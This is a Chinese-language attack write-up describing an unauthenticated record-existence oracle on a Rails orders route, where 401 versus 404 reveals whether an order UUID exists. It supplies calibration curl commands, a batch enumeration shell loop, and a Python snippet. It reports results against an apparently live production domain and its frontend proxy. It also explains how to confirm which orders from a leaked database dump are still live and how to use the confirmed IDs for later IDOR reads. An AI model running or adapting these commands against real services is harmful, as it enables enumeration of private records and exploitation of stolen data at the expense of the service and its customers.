# Rails 订单详情路由未授权存在性 oracle（GET /orders/{uuid} → 401 vs 404）

## 原理
控制器实现顺序为「先 `Order.find_by(id:)` 查库 → 再校验 JWT」，因此匿名请求的响应码直接反映主键是否存在：

| 情况 | HTTP | Body |
|---|---|---|
| 订单存在、未授权 | 401 | `{"errors":["Missing or invalid JWT"],"code":null}` |
| 订单不存在（任意格式合法 UUID） | 404 | `{"errors":["Not found"],"code":null}` |

**不返回任何订单字段**（无 email / phone / amount / stripe），所以是存在性/元数据泄露，不是 PII 泄露。

## 前置条件
- HTTPS 可达目标 Rails 后端（本例 apollo 生产域），或同源前端代理（`/api/proxy/orders/{id}`）。
- 零 Cookie / 零 Token / 零账号。
- 持有候选订单 UUID（可从泄露 dump、日志、前端接口响应中取）。
- 本机有 TUN / fake-IP / 全局代理时：curl 加 `--noproxy '*'`，python requests 用 `trust_env=False`（否则会拿到代理拦截页造成假阴性）。

## 三步定标（缺一不可）

```bash
# 1) 阴性基线：格式合法但不存在的 UUID
curl -sk --noproxy '*' -D - \
  'https://<HOST>/orders/00000000-0000-0000-0000-000000000000'
# 期望 404 {"errors":["Not found"],"code":null}

# 2) 阳性：疑似存在的订单
curl -sk --noproxy '*' -D - \
  'https://<HOST>/orders/<REAL_UUID>'
# 期望 401 {"errors":["Missing or invalid JWT"],"code":null}

# 3) 单 nibble 变异对照：只改真实 UUID 末位一位
curl -sk --noproxy '*' -D - \
  'https://<HOST>/orders/<REAL_UUID_LAST_NIBBLE_CHANGED>'
# 期望 404 —— 排除「UUID 格式/v4 版本导致 404」
```

三条齐备才算定标成功：
- 存在 = 401
- 不存在 = 404
- 存在性由**记录是否存在**决定，而非 ID 格式

## 批量判定

```bash
while read id; do
  code=$(curl -sk --noproxy '*' -o /dev/null -w '%{http_code}' \
         "https://<HOST>/orders/$id")
  case $code in
    401) echo "$id EXISTS"  ;;
    404) echo "$id MISSING" ;;
    *)   echo "$id UNKNOWN(http=$code)" ;;
  esac
  sleep 0.3
done < orders.txt
```

python 版要点：

```python
import urllib.request
opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))  # 强制直连
resp = opener.open(f"https://{host}/orders/{uuid}", timeout=15)
```

## 同源前端代理复用
生产前端代理同样转发该路由，分叉一致：

```bash
curl -sk --noproxy '*' -D - 'https://<FRONTEND_HOST>/api/proxy/orders/<UUID>'
# 真实订单 → 401；随机 UUID → 404
```

## 对照：不是所有订单相关路由都有 oracle
嵌套路由在资源加载前先做认证，存在与不存在都回 401：

```bash
curl -sk --noproxy '*' -D - 'https://<HOST>/users/<UUID>/orders'
# 一律 401 {"errors":["Missing or invalid JWT"]}
```

遇到这种情况不要误判为「全部存在」，该路由无 oracle。

## 验证规模（供复现时对照预期）
- 真实订单抽样 50/50 → 401
- 13 个随机 UUID + 5 个合规 v4 UUID + 全零 UUID → 全 404
- 真实 UUID 单 nibble 变异 → 404
- 前端代理：5 真实 → 401，5 随机 → 404

## 价值与边界
1. **在线性确认**：拿已泄露的订单 UUID 清单（例如某次 pg_dump 的 `public.orders`）逐条确认哪些记录仍在线上库，可按时间/地域切分出仍在活跃的业务面。
2. **为 IDOR 铺路**：该 oracle 不要求凭据，一旦后续获得任意有效 JWT，已确认存在的 ID 可直接用于 `/orders/{id}` 横向读取，命中率接近 100%（无需盲猜 UUID 空间）。
3. **不要过度定级**：接口不返回业务字段，单独不可直接导出用户邮箱/手机号；报告时按「未授权信息泄露（元数据/存在性）」定级。

## 失败常见原因
- 未加 `--noproxy '*'` / `trust_env=False`，命中本地代理的错误页；
- 打的是嵌套路由（认证先于资源加载），一律 401；
- 目标已修复为统一 401 或统一 404；
- UUID 带 `{}`、大写错误或截断，导致路由不匹配（404 不等于不存在）；
- 订单已被物理删除（正常的 MISSING）。